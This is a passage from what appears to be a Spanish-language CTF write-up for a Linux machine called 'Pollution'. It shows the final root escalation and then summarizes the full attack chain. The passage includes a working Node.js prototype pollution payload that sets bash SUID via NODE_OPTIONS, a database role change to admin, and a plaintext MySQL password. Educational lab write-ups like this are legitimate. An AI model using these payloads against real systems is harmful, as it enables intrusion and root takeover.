Este comando `curl` realiza una petición HTTP de tipo POST para **iniciar sesión** en la API enviando las credenciales de un usuario (`username` y `password` con el valor `"dsa"`) en formato JSON, con el fin de que el servidor las valide y devuelva un token de acceso.

```
curl -H "Content-type: application/json" -d '{"username":"dsa", "password":"dsa"}' localhost:3000/auth/login
```

<p align="center">
<img src="images/Pollution comandos.png" width="600" alt="Resultado de Nmap">
</p>

A continuación esta página me dice que tipo de rol tiene este token que he usado [jwt](https://www.jwt.io)

Se puede observar que el token tiene el rol user. 

<p align="center">
<img src="images/Pollution jwt.png" width="600" alt="Resultado de Nmap">
</p>

Para modificar el rol del token del usuario **dsa** se conectará a la bbdd MYSQL:

```
mysql -u webapp_user -pStr0ngP4ssw0rdB*12@1 pollution_api

select * from users;
```

<p align="center">
<img src="images/Pollution user.png" width="600" alt="Resultado de Nmap">
</p>

Este comando modificará el role del usuario **dsa**

```
update users set role='admin' where username='dsa';

select * from users;
```

<p align="center">
<img src="images/Pollution admin.png" width="600" alt="Resultado de Nmap">
</p>

Se sale de la bbdd, y se envia una petición POST a `/auth/login` con las credenciales correctas (`username` y `password`), el servidor valida los datos y te devuelve el **token de sesión (JWT)** como respuesta.

```
curl http://127.0.0.1:3000/auth/login -H "content-type: application/json" -d '{"username":"dsa","password":"dsa"}'
```

<p align="center">
<img src="images/Pollution tokenasdda.png" width="600" alt="Resultado de Nmap">
</p>

Se vuelve a visitar la pagina [jwt](https://www.jwt.io) para revisar el role del token, y se comprueba que esta vez si que es admin.

<p align="center">
<img src="images/Pollution gr 2.png" width="600" alt="Resultado de Nmap">
</p>

### Explotación de Prototype Pollution para RCE y Permisos SUID en Bash

Por último, este comando `curl` envía una petición POST autenticada con un token de administrador (`x-access-token`) al endpoint `/admin/messages/send`, inyectando un payload de Prototype Pollution a través del cuerpo JSON (`-d`). Dicha carga aprovecha una vulnerabilidad en la función de fusión de objetos de la aplicación para contaminar el prototipo global de JavaScript, configurando parámetros internos de Node.js (`NODE_OPTIONS` y `shell`) para forzar la ejecución de un comando del sistema operativo (`chmod +s /usr/bin/bash`) con los privilegios del proceso (en este caso, `root`), lo que otorga permisos SUID al binario de Bash y permite al usuario actual escalar privilegios de manera definitiva en la máquina.

```
curl http://127.0.0.1:3000/admin/messages/send -H "x-access-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiZHNhIiwiaXNfYXV0aCI6dHJ1ZSwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzk0NTIwNTA4LCJleHAiOjE3OTQ1MjQxMDh9.c99zYmZYyF1oHrTeCx_xstyqtHoDrHs7BaxkMV6vCyU" -H "content-type: application/json" -d '{"text":{"constructor":{"prototype":{"shell":"/proc/self/exe","argv0":"console.log(require(\"child_process\").execSync(\"chmod +s /usr/bin/bash\").toString())//","NODE_OPTIONS":"--require /proc/self/cmdline"}}}}'
```

Este comando es donde se comprueba que se ha conseguido obtener el binario SUID

```
ls -la /bin/bash
```

<p align="center">
<img src="images/Pollution suid.png" width="600" alt="Resultado de Nmap">
</p>

```
bash -p
```

<p align="center">
<img src="images/Pollution root.png" width="600" alt="Resultado de Nmap">
</p>

Se obtiene la flag de root.

```
cat /root/root.txt
```

<p align="center">
<img src="images/Pollutionasdasdasd.png" width="600" alt="Resultado de Nmap">
</p>

## Conclusión

**Pollution** es una máquina Linux de alta complejidad que destaca por encadenar múltiples vectores de ataque modernos y tradicionales en diferentes tecnologías (PHP, Apache, Redis, MySQL y Node.js).

El ciclo de intrusión comenzó con la explotación de un panel web vulnerable a **Blind XXE**, lo que facilitó la obtención de credenciales de desarrollador y el acceso al sistema mediante **envenenamiento de sesiones en Redis**. A partir de ahí, se combinó una vulnerabilidad de **LFI** con **cadenas de filtros PHP** para lograr la ejecución inicial de código como `www-data`.

El movimiento lateral hacia el usuario `victor` se consiguió abusando de una mala configuración en los sockets y puertos internos de **PHP-FPM**. Finalmente, la fase de escalada de privilegios a `root` requirió un análisis exhaustivo del código fuente de una API interna en **Node.js**, culminando con la explotación de una vulnerabilidad de **Prototype Pollution** que permitió comprometer por completo la integridad de la máquina.